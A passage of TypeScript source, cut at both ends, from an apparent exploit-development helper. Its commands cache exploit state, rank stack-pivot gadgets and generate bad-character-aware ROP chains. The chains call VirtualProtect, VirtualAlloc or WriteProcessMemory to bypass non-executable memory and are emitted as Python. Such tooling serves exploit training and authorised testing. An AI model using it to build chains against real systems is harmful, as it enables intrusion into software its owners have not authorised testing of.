    rows.push({ Section: "Stack", Field: "writable", Value: String(state.stack.writable) });
    rows.push({ Section: "Stack", Field: "executable", Value: String(state.stack.executable) });
    if (state.stack.alignment !== undefined) {
      rows.push({ Section: "Stack", Field: "alignment", Value: state.stack.alignment.toString() });
    }
    const regNames = Object.keys(state.registers);
    if (regNames.length > 0) {
      for (const reg of regNames) {
        const rs = state.registers[reg]!;
        const val = rs.kind === "constant"
          ? `constant: 0x${(rs.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`
          : rs.kind === "pointer-into-controlled"
            ? `pointer-into-controlled: offset ${rs.offset}`
            : rs.kind;
        rows.push({ Section: "Registers", Field: reg, Value: val });
      }
    }
    const bc = state.constraints.badchars;
    if (bc.length > 0) {
      rows.push({ Section: "Constraints", Field: "badchars", Value: bc.map((b) => `0x${(b & 0xff).toString(16).toUpperCase().padStart(2, "0")}`).join(" ") });
    }
    rows.push({ Section: "Constraints", Field: "apiResolution", Value: state.constraints.apiResolution });
    if (state.constraints.maximumPayloadLength !== undefined) {
      rows.push({ Section: "Constraints", Field: "maximumPayloadLength", Value: state.constraints.maximumPayloadLength.toString() });
    }
    return rows;
  };

  const executeExploitState = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("exploit.state");
    }

    const overrides = isPlainObject(args[0]) ? args[0] as Record<string, unknown> : undefined;

    if (overrides && Object.keys(overrides).length > 0) {
      if (!cachedExploitState) {
        cachedExploitState = {
          control: {
            mechanism: "saved-ret",
            instructionPointerControlled: true,
          },
          stack: {
            controlledBeforeEsp: 0,
            controlledAfterEsp: 0,
            contiguousControlledBytes: 0,
            readable: true,
            writable: true,
            executable: false,
          },
          registers: {},
          constraints: {
            badchars: [],
            apiResolution: "either",
          },
        };
      }
      cachedExploitState = mergeExploitStateOverrides(cachedExploitState, overrides);
      out.section("Exploit State Updated");
    } else if (!cachedExploitState) {
      const rows = [{ Error: "No exploit state cached. Run triage() first, or set fields with exploit.state({...})." }];
      renderRows("Exploit State", rows);
      return toDxResult("Exploit State", rows);
    } else {
      out.section("Exploit State (cached)");
    }

    const rows = formatExploitStateRows(cachedExploitState);
    renderRows("Exploit State", rows);
    setResult({
      command: "exploit.state",
      args: overrides ?? {},
      success: true,
      findings: [cachedExploitState],
      warnings: [],
      errors: [],
    });
    return toDxResult("Exploit State", rows);
  };

  const executeExploitClear = (): DxResult => {
    cachedExploitState = undefined;
    const rows = [{ Status: "Exploit state cleared." }];
    out.section("Exploit State");
    out.info("Cached exploit state cleared.");
    renderRows("Exploit State", rows);
    return toDxResult("Exploit State", rows);
  };

  const executeRopPivots = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.pivots");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Pivots", rows);
      return toDxResult("ROP Pivots", rows);
    }
    const pivotsStale = staleCorpusGuard("ROP Pivots", "rop.pivots");
    if (pivotsStale) return pivotsStale;
    const options = isPlainObject(args[0]) ? args[0] : { register: args[0], minDelta: args[1], verbose: args[2] === true };
    const filterRegister = typeof options.register === "string"
      ? options.register.toLowerCase().trim()
      : undefined;
    const minDelta = typeof options.minDelta === "number" ? options.minDelta : undefined;
    const verbose = options.verbose === true;

    const candidates = currentRopCorpus.gadgets
      .filter((g) =>
        g.capabilities.some((c) => c.kind === "STACK_PIVOT" || c.kind === "STACK_ADJUST")
        && firstKnownAddress(g) !== undefined)
      .sort((a, b) => {
        const aLen = a.instructions.length;
        const bLen = b.instructions.length;
        if (aLen !== bLen) return aLen - bLen;
        return b.score - a.score;
      });

    const rows: Array<Record<string, string>> = [];
    for (const gadget of candidates) {
      const addr = firstKnownAddress(gadget)!;
      const { source, sourceRegister, adjustment, clobbers } = classifyPivotSource(gadget);
      const seq = gadgetSequence(gadget);
      const module = gadget.locations.find((l) => l.virtualAddress !== undefined)?.module ?? "unknown";

      if (filterRegister && sourceRegister !== filterRegister) continue;
      if (minDelta !== undefined && source === "esp-adjust") {
        if (adjustment === undefined || Math.abs(adjustment) < minDelta) continue;
      }

      const addrHex = `0x${addr.toString(16).toUpperCase().padStart(8, "0")}`;
      const compact = {
        Address: addrHex,
        Sequence: seq,
        Type: source,
        Stack: gadgetStackDisplay(gadget),
        Score: gadget.score.toString(),
      };
      rows.push(verbose ? {
        ...compact,
        Source: sourceRegister ?? (adjustment !== undefined ? `ESP ${adjustment >= 0 ? "+" : ""}${adjustment}` : "indirect"),
        Clobbers: clobbers.join(", "),
        Module: module,
      } : compact);
    }

    const title = `ROP Pivots (${rows.length} found)`;
    out.section(title);
    if (rows.length === 0) {
      out.warn("No pivot gadgets found in the corpus.");
    } else {
      out.info(`${rows.length} pivot gadget(s) ranked by instruction count and score.`);
    }
    renderRows(title, rows);
    setResult({
      command: "rop.pivots",
      args: options,
      success: rows.length > 0,
      findings: rows,
      warnings: [],
      errors: [],
    });
    return toDxResult(title, rows);
  };

  const parseChainTargets = (spec: unknown): ChainTarget[] => {
    if (Array.isArray(spec)) {
      return spec
        .filter((entry) => isPlainObject(entry))
        .map((entry) => ({ register: String((entry as Record<string, unknown>).register ?? ""), value: Number((entry as Record<string, unknown>).value ?? 0) }))
        .filter((target) => target.register.length > 0);
    }
    if (isPlainObject(spec)) {
      return Object.entries(spec).map(([register, value]) => ({ register, value: Number(value) }));
    }
    return [];
  };

  const parseBadcharsOption = (value: unknown): number[] => {
    const parsed = parseHexByteList(value);
    if (!Array.isArray(parsed)) {
      return [];
    }
    return parsed.filter((entry): entry is number => Number.isInteger(entry) && entry >= 0 && entry <= 0xff);
  };

  const renderFlatFrame = (
    command: string,
    title: string,
    options: Record<string, unknown>,
    plan: FlatFramePlan,
  ): DxResult => {
    const python = formatChainPython(plan);
    out.section(title);
    out.info(`Words: ${plan.steps.length} | Stack: ${plan.stackBytes} bytes`);
    if (plan.badchars.length > 0) {
      out.info(`Badchars: ${plan.badchars.map((byte) => `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`).join(", ")}`);
    }
    for (const line of python) {
      out.print(line);
    }
    for (const warning of plan.warnings) {
      out.warn(warning);
    }

    const rows = plan.steps.map((step) => ({
      Word: step.placeholder ?? `0x${(step.value! >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
      Meaning: step.comment,
    }));
    renderRows(title, rows);
    setResult({
      command,
      args: options,
      success: plan.badcharViolations.length === 0,
      findings: [{ ...plan, python }],
      warnings: plan.warnings,
      errors: plan.badcharViolations,
    });
    return toDxResult(title, rows);
  };

  const executeRopChain = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.chain");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Chain", rows);
      setResult({ command: "rop.chain", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP Chain", rows);
    }

    const options = isPlainObject(args[0]) ? args[0] : {};
    const positionalTargets: ChainTarget[] = [];
    if (!isPlainObject(args[0])) {
      for (let i = 0; i + 1 < args.length; i += 2) {
        if (typeof args[i] === "string") {
          positionalTargets.push({ register: args[i] as string, value: Number(args[i + 1]) });
        }
      }
    }
    const targets = positionalTargets.length > 0
      ? positionalTargets
      : parseChainTargets(options.set ?? options.targets ?? options);
    if (targets.length === 0) {
      const rows = [{ Error: 'rop.chain requires register/value pairs, e.g. rop.chain("eax", 0xDEADBEEF).' }];
      renderRows("ROP Chain", rows);
      setResult({ command: "rop.chain", args: options, success: false, findings: [], warnings: [], errors: ["No chain targets provided."] });
      return toDxResult("ROP Chain", rows);
    }

    const plan = planRegisterSetup(currentRopCorpus, targets);
    const python = formatChainPython(plan);

    out.section("ROP Chain (register setup)");
    out.info(`Satisfied: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
    for (const line of python) {
      out.print(line);
    }
    const warnings = plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`);
    for (const warning of warnings) {
      out.warn(warning);
    }

    const rows = plan.steps.map((step) => ({
      Word: step.kind === "gadget" ? `0x${step.address!.toString(16).toUpperCase().padStart(8, "0")}` : `0x${(step.value! >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
      Meaning: step.comment,
    }));
    renderRows("ROP Chain", rows);
    setResult({
      command: "rop.chain",
      args: options,
      success: plan.unsatisfied.length === 0,
      findings: [{ ...plan, python }],
      warnings,
      errors: [],
    });
    return toDxResult("ROP Chain", rows);
  };

  const executeRopConstruct = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.construct");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("Value Construction", rows);
      setResult({ command: "rop.construct", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("Value Construction", rows);
    }
    const constructStale = staleCorpusGuard("Value Construction", "rop.construct");
    if (constructStale) return constructStale;
    const register = typeof args[0] === "string" ? args[0].toLowerCase() : undefined;
    const rawValue = args[1] !== undefined ? Number(args[1]) : NaN;
    const value = Number.isFinite(rawValue) ? rawValue >>> 0 : undefined;
    const badchars = Array.isArray(parseHexByteList(args[2])) ? parseHexByteList(args[2]) as number[] : [];
    const preserve = parseRegisterList(args[3]);
    if (!register || value === undefined) {
      const rows = [{ Error: 'rop.construct requires register and value, e.g. rop.construct("edx", 0x1000, [0x00])' }];
      renderRows("Value Construction", rows);
      setResult({ command: "rop.construct", args: { register, value }, success: false, findings: [], warnings: [], errors: ["Missing register or value."] });
      return toDxResult("Value Construction", rows);
    }
    const recipe = solveValue(currentRopCorpus, register, value, badchars, preserve, buildStableAddressPredicate());
    if (!recipe) {
      const preserveNote = preserve.length > 0 ? ` while preserving ${preserve.join(", ")}` : "";
      const rows = [{ Error: `No arithmetic construction found for ${register} = ${hex32(value)}${preserveNote}` }];
      renderRows("Value Construction", rows);
      setResult({ command: "rop.construct", args: { register, value, badchars, preserve }, success: false, findings: [], warnings: [], errors: [`No recipe found for ${register} = ${hex32(value)}${preserveNote}`] });
      return toDxResult("Value Construction", rows);
    }
    // ret N padding must sit after the following gadget address, not before it.
    recipe.steps = fixRetImmPadding(recipe.steps);
    out.section(`Value Construction: ${register} = ${hex32(value)}`);
    out.info(`Recipe: ${recipe.recipe} | Stack: ${recipe.stackBytes} bytes${recipe.scratchRegister ? ` | Scratch: ${recipe.scratchRegister}` : ""} | Clobbers: ${recipe.clobbers.join(", ")}`);
    // Incidental clobbers = everything the recipe changes besides the target and
    // the (deliberate) scratch register.
    const collateral = recipe.clobbers.filter((r) => r !== register && r !== recipe.scratchRegister);
    if (collateral.length > 0) {
      out.warn(`Side effect: this recipe also changes ${collateral.join(", ")} (harmless unless you need ${collateral.length > 1 ? "them" : "it"} preserved). To keep a register live, pass it as the 4th arg, e.g. rop.construct("${register}", ..., "<badchars>", "${collateral[0]}").`);
    }
    const python = formatChainPython({ steps: recipe.steps });
    for (const line of python) {
      out.print(line);
    }
    const rows = recipe.steps.map((step) => ({
      Type: step.kind,
      Value: step.address !== undefined ? hex32(step.address) : step.value !== undefined ? hex32(step.value) : step.placeholder ?? "",
      Meaning: step.comment,
    }));
    renderRows("Value Construction", rows);
    setResult({
      command: "rop.construct",
      args: { register, value, badchars },
      success: true,
      findings: [{ recipe: recipe.recipe, steps: recipe.steps, scratchRegister: recipe.scratchRegister, stackBytes: recipe.stackBytes, clobbers: recipe.clobbers }],
      warnings: [],
      errors: [],
    });
    return toDxResult("Value Construction", rows);
  };

  const executeRopSetup = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.setup");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("Register Setup", rows);
      setResult({ command: "rop.setup", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("Register Setup", rows);
    }
    const setupStale = staleCorpusGuard("Register Setup", "rop.setup");
    if (setupStale) return setupStale;
    const targets = parseRegisterTargets(args[0]);
    const badchars = Array.isArray(parseHexByteList(args[1])) ? parseHexByteList(args[1]) as number[] : [];
    if (Object.keys(targets).length === 0) {
      const rows = [{ Error: 'rop.setup requires register=value pairs, e.g. rop.setup("edi=0x10001000 ebx=0x40", "00 0A 0D")' }];
      renderRows("Register Setup", rows);
      setResult({ command: "rop.setup", args: {}, success: false, findings: [], warnings: [], errors: ["No target registers."] });
      return toDxResult("Register Setup", rows);
    }
    const plan = planRegisterSetupPacking(currentRopCorpus, targets, badchars, buildStableAddressPredicate());
    out.section(`Register Setup: ${Object.keys(targets).join(", ")}`);
    out.info(`Set ${plan.ordered.length}/${Object.keys(targets).length} register(s) | Stack: ${plan.stackBytes} bytes | Order: ${plan.ordered.join(" -> ") || "n/a"}`);
    if (plan.steps.length > 0) {
      const python = formatChainPython({ steps: plan.steps });
      for (const line of python) out.print(line);
    }
    if (!plan.success) {
      out.warn("Some registers could not be set without clobbering a finalized one:");
      for (const item of plan.unresolved) out.warn(`  ${item.register}: ${item.reason}`);
    }
    const rows: Array<Record<string, string>> = plan.steps.map((step) => ({
      Type: step.kind,
      Value: step.address !== undefined ? hex32(step.address) : step.value !== undefined ? hex32(step.value) : step.placeholder ?? "",
      Meaning: step.comment,
    }));
    if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: "no gadgets selected" });
    renderRows("Register Setup", rows);
    setResult({
      command: "rop.setup",
      args: { targets, badchars },
      success: plan.success,
      findings: [{ ordered: plan.ordered, unresolved: plan.unresolved, steps: plan.steps, stackBytes: plan.stackBytes }],
      warnings: plan.unresolved.map((item) => `${item.register}: ${item.reason}`),
      errors: [],
    });
    return toDxResult("Register Setup", rows);
  };

  const executeRopChainVp = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.chain_vp");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP VirtualProtect Chain", rows);
      setResult({ command: "rop.chain_vp", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP VirtualProtect Chain", rows);
    }
    const chainVpStale = staleCorpusGuard("ROP VirtualProtect Chain", "rop.chain_vp");
    if (chainVpStale) return chainVpStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : {
          virtualProtect: args[0],
          retGadget: args[1],
          returnAddress: args[2],
          lpAddress: args[3],
          dwSize: args[4],
          writable: args[5],
          flNewProtect: args[6],
          mode: args[7],
          badchars: args[8],
        };
    const params: VirtualProtectParams = {
      virtualProtect: options.virtualProtect !== undefined ? Number(options.virtualProtect) : undefined,
      retGadget: options.retGadget !== undefined ? Number(options.retGadget) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      lpAddress: options.lpAddress !== undefined ? Number(options.lpAddress) : undefined,
      dwSize: options.dwSize !== undefined ? Number(options.dwSize) : undefined,
      writable: options.writable !== undefined ? Number(options.writable) : undefined,
      flNewProtect: options.flNewProtect !== undefined ? Number(options.flNewProtect) : undefined,
      mode: options.mode === "direct" ? "direct" : "ret-slide",
      badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) as number[] : undefined,
    };

    const plan = planVirtualProtect(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
    const python = formatChainPython(plan);
    const sectionLabel = plan.hasPushad
      ? "ROP Chain — VirtualProtect (PUSHAD)"
      : "ROP Register Setup — VirtualProtect (PUSHAD missing)";

    out.section(sectionLabel);
    if (!plan.hasPushad) {
      out.warn("pushad ; ret gadget not found — output is a partial register-setup sketch, not an executable chain. Use frame_vp for a flat stdcall frame instead.");
    }
    out.info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
    if (plan.placeholders.length > 0) {
      out.info(`Define before use: ${plan.placeholders.join(", ")} (e.g. VIRTUALPROTECT via sc.iat_find("VirtualProtect"))`);
    }
    for (const line of python) {
      out.print(line);
    }
    const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
    for (const warning of warnings) {
      out.warn(warning);
    }

    const rows = plan.steps.map((step) => ({
      Word: step.kind === "gadget"
        ? `0x${step.address!.toString(16).toUpperCase().padStart(8, "0")}`
        : step.placeholder ?? `0x${(step.value! >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
      Meaning: step.comment,
    }));
    renderRows(sectionLabel, rows);
    setResult({
      command: "rop.chain_vp",
      args: options,
      success: plan.hasPushad && plan.unsatisfied.length === 0,
      findings: [{ ...plan, python }],
      warnings,
      errors: [],
    });
    return toDxResult(sectionLabel, rows);
  };

  const executeRopChainWpm = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.chain_wpm");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP WriteProcessMemory Chain", rows);
      setResult({ command: "rop.chain_wpm", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP WriteProcessMemory Chain", rows);
    }
    const chainWpmStale = staleCorpusGuard("ROP WriteProcessMemory Chain", "rop.chain_wpm");
    if (chainWpmStale) return chainWpmStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : {
          writeProcessMemory: args[0],
          returnAddress: args[1],
          lpBuffer: args[2],
          nSize: args[3],
          writable: args[4],
          badchars: args[5],
        };
    const params: WriteProcessMemoryParams = {
      writeProcessMemory: options.writeProcessMemory !== undefined ? Number(options.writeProcessMemory) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      lpBuffer: options.lpBuffer !== undefined ? Number(options.lpBuffer) : undefined,
      nSize: options.nSize !== undefined ? Number(options.nSize) : undefined,
      writable: options.writable !== undefined ? Number(options.writable) : undefined,
      badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) as number[] : undefined,
    };

    const plan = planWriteProcessMemory(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
    const python = formatChainPython(plan);
    const sectionLabel = plan.hasPushad
      ? "ROP Chain — WriteProcessMemory (PUSHAD)"
      : "ROP Register Setup — WriteProcessMemory (PUSHAD missing)";

    out.section(sectionLabel);
    if (!plan.hasPushad) {
      out.warn("pushad ; ret gadget not found — output is a partial register-setup sketch, not an executable chain. Use frame_wpm for a flat stdcall frame instead.");
    }
    out.info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
    if (plan.placeholders.length > 0) {
      out.info(`Define before use: ${plan.placeholders.join(", ")}`);
    }
    for (const line of python) {
      out.print(line);
    }
    const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
    for (const warning of warnings) {
      out.warn(warning);
    }

    const rows = plan.steps.map((step) => ({
      Word: step.kind === "gadget"
        ? `0x${step.address!.toString(16).toUpperCase().padStart(8, "0")}`
        : step.placeholder ?? `0x${(step.value! >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
      Meaning: step.comment,
    }));
    renderRows(sectionLabel, rows);
    setResult({
      command: "rop.chain_wpm",
      args: options,
      success: plan.hasPushad && plan.unsatisfied.length === 0,
      findings: [{ ...plan, python }],
      warnings,
      errors: [],
    });
    return toDxResult(sectionLabel, rows);
  };

  const executeRopChainVa = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.chain_va");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP VirtualAlloc Chain", rows);
      setResult({ command: "rop.chain_va", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP VirtualAlloc Chain", rows);
    }
    const chainVaStale = staleCorpusGuard("ROP VirtualAlloc Chain", "rop.chain_va");
    if (chainVaStale) return chainVaStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : {
          virtualAlloc: args[0],
          returnAddress: args[1],
          lpAddress: args[2],
          flAllocationType: args[3],
          flProtect: args[4],
          badchars: args[5],
        };
    const params: VirtualAllocParams = {
      virtualAlloc: options.virtualAlloc !== undefined ? Number(options.virtualAlloc) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      lpAddress: options.lpAddress !== undefined ? Number(options.lpAddress) : undefined,
      flAllocationType: options.flAllocationType !== undefined ? Number(options.flAllocationType) : undefined,
      flProtect: options.flProtect !== undefined ? Number(options.flProtect) : undefined,
      badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) as number[] : undefined,
    };

    const plan = planVirtualAlloc(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
    const python = formatChainPython(plan);
    const sectionLabel = plan.hasPushad
      ? "ROP Chain — VirtualAlloc (PUSHAD)"
      : "ROP Register Setup — VirtualAlloc (PUSHAD missing)";

    out.section(sectionLabel);
    if (!plan.hasPushad) {
      out.warn("pushad ; ret gadget not found — output is a partial register-setup sketch, not an executable chain. Use frame_va for a flat stdcall frame instead.");
    }
    out.info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
    if (plan.placeholders.length > 0) {
      out.info(`Define before use: ${plan.placeholders.join(", ")}`);
    }
    for (const line of python) {
      out.print(line);
    }
    const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
    for (const warning of warnings) {
      out.warn(warning);
    }

    const rows = plan.steps.map((step) => ({
      Word: step.kind === "gadget"
        ? `0x${step.address!.toString(16).toUpperCase().padStart(8, "0")}`
        : step.placeholder ?? `0x${(step.value! >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
      Meaning: step.comment,
    }));
    renderRows(sectionLabel, rows);
    setResult({
      command: "rop.chain_va",
      args: options,
      success: plan.hasPushad && plan.unsatisfied.length === 0,
      findings: [{ ...plan, python }],
      warnings,
      errors: [],
    });
    return toDxResult(sectionLabel, rows);
  };

  const executeRopFrameVp = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.frame_vp");
    }
    const options = isPlainObject(args[0])
      ? args[0]
      : {
          virtualProtect: args[0],
          returnAddress: args[1],
          lpAddress: args[2],
          dwSize: args[3],
          flNewProtect: args[4],
          writable: args[5],
          badchars: parseHexByteList(args[6]),
        };
    const params: VirtualProtectFrameParams = {
      virtualProtect: options.virtualProtect !== undefined ? Number(options.virtualProtect) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      lpAddress: options.lpAddress !== undefined ? Number(options.lpAddress) : undefined,
      dwSize: options.dwSize !== undefined ? Number(options.dwSize) : undefined,
      flNewProtect: options.flNewProtect !== undefined ? Number(options.flNewProtect) : undefined,
      writable: options.writable !== undefined ? Number(options.writable) : undefined,
      badchars: parseBadcharsOption(options.badchars),
    };
    return renderFlatFrame("rop.frame_vp", "ROP Frame — VirtualProtect (stdcall)", options, planVirtualProtectFrame(params));
  };

  const executeRopFrameWpm = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.frame_wpm");
    }
    const options = isPlainObject(args[0])
      ? args[0]
      : {
          writeProcessMemory: args[0],
          returnAddress: args[1],
          hProcess: args[2],
          lpBaseAddress: args[3],
          lpBuffer: args[4],
          nSize: args[5],
          writable: args[6],
          badchars: parseHexByteList(args[7]),
        };
    const params: WriteProcessMemoryFrameParams = {
      writeProcessMemory: options.writeProcessMemory !== undefined ? Number(options.writeProcessMemory) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      hProcess: options.hProcess !== undefined ? Number(options.hProcess) : undefined,
      lpBaseAddress: options.lpBaseAddress !== undefined ? Number(options.lpBaseAddress) : undefined,
      lpBuffer: options.lpBuffer !== undefined ? Number(options.lpBuffer) : undefined,
      nSize: options.nSize !== undefined ? Number(options.nSize) : undefined,
      writable: options.writable !== undefined ? Number(options.writable) : undefined,
      badchars: parseBadcharsOption(options.badchars),
    };
    return renderFlatFrame("rop.frame_wpm", "ROP Frame — WriteProcessMemory (stdcall)", options, planWriteProcessMemoryFrame(params));
  };

  const executeRopFrameVa = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.frame_va");
    }
    const options = isPlainObject(args[0])
      ? args[0]
      : {
          virtualAlloc: args[0],
          returnAddress: args[1],
          lpAddress: args[2],
          dwSize: args[3],
          flAllocationType: args[4],
          flProtect: args[5],
          badchars: parseHexByteList(args[6]),
        };
    const params: VirtualAllocFrameParams = {
      virtualAlloc: options.virtualAlloc !== undefined ? Number(options.virtualAlloc) : undefined,
      returnAddress: options.returnAddress !== undefined ? Number(options.returnAddress) : undefined,
      lpAddress: options.lpAddress !== undefined ? Number(options.lpAddress) : undefined,
      dwSize: options.dwSize !== undefined ? Number(options.dwSize) : undefined,
      flAllocationType: options.flAllocationType !== undefined ? Number(options.flAllocationType) : undefined,
      flProtect: options.flProtect !== undefined ? Number(options.flProtect) : undefined,
      badchars: parseBadcharsOption(options.badchars),
    };
    return renderFlatFrame("rop.frame_va", "ROP Frame — VirtualAlloc (stdcall)", options, planVirtualAllocFrame(params));
  };

  const parseFrameWordToken = (token: string): FrameWord => {
    const t = token.trim();
    // [0xSLOT] / [SLOT] -> dereference the IAT slot at runtime (ASLR-proof API address).
    const deref = /^\[\s*(0x)?([0-9a-fA-F]+)\s*\]$/.exec(t);
    if (deref) return { derefSlot: parseInt(deref[2], 16) >>> 0, comment: `*0x${deref[2]}` };
    if (/^0x[0-9a-fA-F]+$/.test(t)) return { value: parseInt(t, 16) >>> 0, comment: t };
    if (/^[0-9]+$/.test(t)) return { value: Number(t) >>> 0, comment: t };
    // A bare hex-digit token missing its 0x prefix (has a-f, so it can't be a
    // decimal) is a mistyped address, NOT a symbolic placeholder. Interpret it as
    // hex — never emit it raw as an undefined symbol.
    if (/^[0-9a-fA-F]+$/.test(t)) {
      return { value: parseInt(t, 16) >>> 0, comment: `0x${t} (assumed hex — no 0x prefix)`, assumedHex: true };
    }
    return { placeholder: t.toUpperCase(), comment: t };
  };

  const executeRopFrameWrite = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.frame_write");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Write Frame", rows);
      setResult({ command: "rop.frame_write", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP Write Frame", rows);
    }
    const stale = staleCorpusGuard("ROP Write Frame", "rop.frame_write");
    if (stale) return stale;

    const bufToken = typeof args[0] === "string" ? args[0].trim() : undefined;
    const wordsSpec = typeof args[1] === "string" ? args[1] : undefined;
    const badchars = Array.isArray(parseHexByteList(args[2])) ? parseHexByteList(args[2]) as number[] : [];
    const words = (wordsSpec ?? "").split(/[\s,]+/).filter((w) => w.length > 0).map(parseFrameWordToken);
    if (!bufToken || words.length === 0) {
      const rows = [{ Error: 'rop.frame_write requires a buffer and ordered frame words, e.g. rop.frame_write("BUF", "VIRTUALALLOC POST_CALL 0x0 0x1000 0x3000 0x40", "00 0A 0D")' }];
      renderRows("ROP Write Frame", rows);
      setResult({ command: "rop.frame_write", args: {}, success: false, findings: [], warnings: [], errors: ["Missing buffer or frame words."] });
      return toDxResult("ROP Write Frame", rows);
    }
    const buf = /^0x[0-9a-fA-F]+$/.test(bufToken)
      ? { value: parseInt(bufToken, 16) >>> 0 }
      : { placeholder: bufToken.toUpperCase() };

    const plan = planWriteFrame(currentRopCorpus, buf, words, badchars, buildStableAddressPredicate());

    out.section("ROP Write Frame (no PUSHAD)");
    for (const w of words) {
      if (w.assumedHex) out.warn(`Frame word "${w.comment.split(" ")[0]}" had no 0x prefix — assumed hex ${hex32(BigInt(w.value!))}. Add 0x to be explicit.`);
    }
    if (plan.success) {
      const g = plan.gadgets;
      out.info(`Store: ${g.store !== undefined ? hex32(g.store) : "?"} | Advance: ${g.advance !== undefined ? hex32(g.advance) : "n/a"} | Pivot: ${g.pivot !== undefined ? hex32(g.pivot) : "?"} | Stack: ${plan.stackBytes} bytes`);
      if (plan.placeholders.length > 0) out.info(`Define before use: ${plan.placeholders.join(", ")}`);
      out.info("Frame layout (built in BUF, then ESP pivots onto it):");
      words.forEach((w, i) => {
        const shown = w.derefSlot !== undefined ? `*${hex32(w.derefSlot)}` : w.placeholder ?? hex32(w.value!);
        out.print(`  BUF+0x${(i * 4).toString(16).padStart(2, "0")} = ${shown}  (${i === 0 ? "API (ret dispatches here)" : i === 1 ? "post-call target — MUST be executable" : `arg${i - 1}`})`);
      });
      const python = formatChainPython({ steps: plan.steps });
      for (const line of python) out.print(line);
    }
    for (const u of plan.unsatisfied) out.warn(u);
    if (!plan.success && plan.unsatisfied.length === 0) out.warn("No frame produced.");

    const rows: Array<Record<string, string>> = plan.steps.map((step) => ({
      Type: step.kind,
      Value: step.address !== undefined ? hex32(step.address) : step.value !== undefined ? hex32(step.value) : step.placeholder ?? "",
      Meaning: step.comment,
    }));
